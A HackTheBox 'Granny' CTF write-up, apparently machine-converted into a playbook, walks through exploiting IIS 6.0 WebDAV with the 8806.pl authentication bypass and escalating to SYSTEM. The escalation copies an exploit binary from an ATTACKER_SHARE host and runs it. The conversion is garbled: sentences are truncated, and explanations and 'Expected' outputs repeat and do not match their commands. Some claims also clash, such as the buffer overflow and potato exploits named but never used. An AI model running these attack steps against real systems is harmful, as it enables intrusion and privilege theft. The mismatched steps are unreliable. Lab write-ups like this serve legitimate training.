---
id: challenge-granny-c47c33
name: Granny
description: Welcome to my another writeup! In this HackTheBox Granny machine, you'll learn: Exploiting Microsoft IIS 6.0 WebDAV 'ScStoragePathFromUrl' Remote Buffer Overflow, privilege escalation via exploiting MS09-020 Kernel Exploit, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [granny, file_upload, unknown]
tools: [nmap, curl, netcat, python, file, radare2]
artifacts: [.txt, .zip]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-b924e36f4c81
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Granny

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-b924e36f4c81.json` (`TECH-D00E9511E826478D`)
**Source validation:** `imported`

## When to use

- Granny
- file_upload
- Unknown

## Steps

### 1. Service Enumeration

Create 2 environment variables for convenience: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, we have 1 port is opened:

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:02:01(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:02:03(HKT)]
└> export LHOST=`ifconfig tun0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:02:06(HKT)] └> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN scanning/rustscan.txt [...] Open {target_ip}:80 [...] PORT STATE SERVICE REASON VERSION 80/tcp open http syn-ack Microsoft IIS httpd 6.0 | http-webdav-scan: | Server Type: Microsoft-IIS/6.0 | WebDAV type: Unknown | Allowed Methods: OPTIONS, TRACE, GET, HEAD, DELETE, COPY, MOVE, PROPFIND, PROPPATCH, SEARCH, MKCOL, LOCK, UNLOCK | 

### 2. HTTP on TCP port 80

Adding a new host to /etc/hosts: Home page: In here, we can see that the web application is using Microsoft IIS (Internet Information Services) version 6, and the index page (/) is currently under construction. Note: Microsoft IIS is an extensible web server created by Microsoft for use with the Windows NT family. (From https://en.wikipedia.org/wiki/Internet_Information_Services) Normally, you would see IIS version 10, so right off the bat, when I saw the ancient old IIS version 6 (Released on 2

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:03:04(HKT)]
└> echo "$RHOSTS granny.htb" | sudo tee -a /etc/hosts
{target_ip} granny.htb
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:04:43(HKT)] └> searchsploit iis 6.0 -------------------------------------------------------------------------------------------------- --------------------------------- Exploit Title | Path -------------------------------------------------------------------------------------------------- --------------------------------- Microsoft IIS 4.0/5.0/6.0 - Internal IP Address/Internal Network Name Disclosure | windows/remote/21057.txt Microsof

### 3. Initial Foothold

We can mirror 8806.pl and see what it does: After reading all the ~~poorly~~ written Perl code and research on CVE-2009-1122, CVE-2009-1535, Microsoft IIS 6.0 WebDAV has a vulnerability that fails to properly handle unicode tokens when parsing the URI and sending back data. Attackers can read, list, download, upload files into a password protected WebDAV folder. So, let's test the exploit: Try to upload a file to the webroot directory: It uploaded our testing file! And we can read that file! Let

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:25:52(HKT)]
└> searchsploit -m 8806
  Exploit: Microsoft IIS 6.0 - WebDAV Remote Authentication Bypass (2)
      URL: https://www.exploit-db.com/exploits/8806
     Path: /usr/share/exploitdb/exploits/windows/remote/8806.pl
    Codes: CVE-2009-1122, CVE-2009-1535
 Verified: True
File Type: Perl script text executable
Copied to: /home/siunam/ctf/htb/Machines/Granny/8806.pl
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:36(HKT)] └> perl 8806.pl $ Microsoft IIS 6.0 WebDAV Remote Authentication Bypass Exploit $ written by ka0x $ 25/05/2009 usage: perl $0 example: perl $0 localhost dir/ perl $0 localhost dir/file.txt ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:50(HKT)] └> perl 8806.pl granny.htb foobar write 'help' for get help list $> help - OPTIONS - help give this help list source get file content path get directory contents put

### 4. Initial Foothold (command 2)

We can mirror 8806.pl and see what it does: After reading all the ~~poorly~~ written Perl code and research on CVE-2009-1122, CVE-2009-1535, Microsoft IIS 6.0 WebDAV has a vulnerability that fails to properly handle unicode tokens when parsing the URI and sending back data. Attackers can read, list, download, upload files into a password protected WebDAV folder. So, let's test the exploit: Try to upload a file to the webroot directory: It uploaded our testing file! And we can read that file! Let

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:29:07(HKT)]
└> echo -n 'testing' > testing.txt
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:36(HKT)] └> perl 8806.pl $ Microsoft IIS 6.0 WebDAV Remote Authentication Bypass Exploit $ written by ka0x $ 25/05/2009 usage: perl $0 example: perl $0 localhost dir/ perl $0 localhost dir/file.txt ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:50(HKT)] └> perl 8806.pl granny.htb foobar write 'help' for get help list $> help - OPTIONS - help give this help list source get file content path get directory contents put

### 5. Initial Foothold (command 3)

We can mirror 8806.pl and see what it does: After reading all the ~~poorly~~ written Perl code and research on CVE-2009-1122, CVE-2009-1535, Microsoft IIS 6.0 WebDAV has a vulnerability that fails to properly handle unicode tokens when parsing the URI and sending back data. Attackers can read, list, download, upload files into a password protected WebDAV folder. So, let's test the exploit: Try to upload a file to the webroot directory: It uploaded our testing file! And we can read that file! Let

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:37:02(HKT)]
└> curl http://granny.htb/foobarmy_file.txt
testing
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:36(HKT)] └> perl 8806.pl $ Microsoft IIS 6.0 WebDAV Remote Authentication Bypass Exploit $ written by ka0x $ 25/05/2009 usage: perl $0 example: perl $0 localhost dir/ perl $0 localhost dir/file.txt ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:50(HKT)] └> perl 8806.pl granny.htb foobar write 'help' for get help list $> help - OPTIONS - help give this help list source get file content path get directory contents put

### 6. NT AUTHORITY\\NETWORK SERVICE to NT AUTHORITY\\SYSTEM

After gaining initial foothold, the first thing we can do is escalate our privilege to a higher level of privilege, like SYSTEM or Administrators user. To do so, we need to enumerate the system. Find local users: Non-default local user: Lakis User Lakis details: This user isn't a member of Administrator. Check current user's privilege: In here, we have SeImpersonatePrivilege. Maybe we can abuse SeImpersonatePrivilege to escalate our privilege to SYSTEM via potato exploits. Note: By default, all

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|19:20:41(HKT)]
└> mv /home/siunam/Downloads/MS09-020-KB970483-CVE-2009-1535-IIS6.zip .
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|19:20:43(HKT)]
└> unzip MS09-020-KB970483-CVE-2009-1535-IIS6.zip
Archive:  MS09-020-KB970483-CVE-2009-1535-IIS6.zip
   creating: MS09-020-KB970483-CVE-2009-1535-IIS6/
  inflating: MS09-020-KB970483-CVE-2009-1535-IIS6/IIS6.0.exe
```

**Expected:** c:\windows\system32\inetsrv>net user [...] ------------------------------------------------------------------------------- Administrator ASPNET Guest IUSR_GRANPA IWAM_GRANPA Lakis SUPPORT_388945a0 ... c:\windows\system32\inetsrv>net user Lakis User name Lakis Full Name Papalakis [...] Local Group Memberships *Users Global Group memberships *None ... c:\windows\system32\inetsrv>whoami /priv [...] Privilege Name Description State ============================= ======================================

### 7. NT AUTHORITY\\NETWORK SERVICE to NT AUTHORITY\\SYSTEM (command 2)

After gaining initial foothold, the first thing we can do is escalate our privilege to a higher level of privilege, like SYSTEM or Administrators user. To do so, we need to enumerate the system. Find local users: Non-default local user: Lakis User Lakis details: This user isn't a member of Administrator. Check current user's privilege: In here, we have SeImpersonatePrivilege. Maybe we can abuse SeImpersonatePrivilege to escalate our privilege to SYSTEM via potato exploits. Note: By default, all

```bash
c:\windows\system32\inetsrv>copy \\{target_ip}\ATTACKER_SHARE\IIS6.0.exe C:\Windows\Temp\IIS6.0.exe
        1 file(s) copied.
```

**Expected:** c:\windows\system32\inetsrv>net user [...] ------------------------------------------------------------------------------- Administrator ASPNET Guest IUSR_GRANPA IWAM_GRANPA Lakis SUPPORT_388945a0 ... c:\windows\system32\inetsrv>net user Lakis User name Lakis Full Name Papalakis [...] Local Group Memberships *Users Global Group memberships *None ... c:\windows\system32\inetsrv>whoami /priv [...] Privilege Name Description State ============================= ======================================

### 8. NT AUTHORITY\\NETWORK SERVICE to NT AUTHORITY\\SYSTEM (command 3)

After gaining initial foothold, the first thing we can do is escalate our privilege to a higher level of privilege, like SYSTEM or Administrators user. To do so, we need to enumerate the system. Find local users: Non-default local user: Lakis User Lakis details: This user isn't a member of Administrator. Check current user's privilege: In here, we have SeImpersonatePrivilege. Maybe we can abuse SeImpersonatePrivilege to escalate our privilege to SYSTEM via potato exploits. Note: By default, all

```bash
c:\windows\system32\inetsrv>C:\Windows\Temp\IIS6.0.exe whoami
nt authority\system
-------------------------------------------
kindle-->Got WMI process Pid: 1872
begin to try
kindle-->Found token SYSTEM
kindle-->Command:whoami
```

**Expected:** c:\windows\system32\inetsrv>net user [...] ------------------------------------------------------------------------------- Administrator ASPNET Guest IUSR_GRANPA IWAM_GRANPA Lakis SUPPORT_388945a0 ... c:\windows\system32\inetsrv>net user Lakis User name Lakis Full Name Papalakis [...] Local Group Memberships *Users Global Group memberships *None ... c:\windows\system32\inetsrv>whoami /priv [...] Privilege Name Description State ============================= ======================================

### 9. Rooted

root.txt:

**Expected:** C:\Documents and Settings\Administrator\Desktop>type root.txt {Redacted}

## Placeholders to review

`HKT`, `RHOSTS`, `LHOST`, `IIS`, `CVE`, `MS09`, `KB970483`, `IIS6`, `ATTACKER_SHARE`, `WMI`, `SYSTEM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
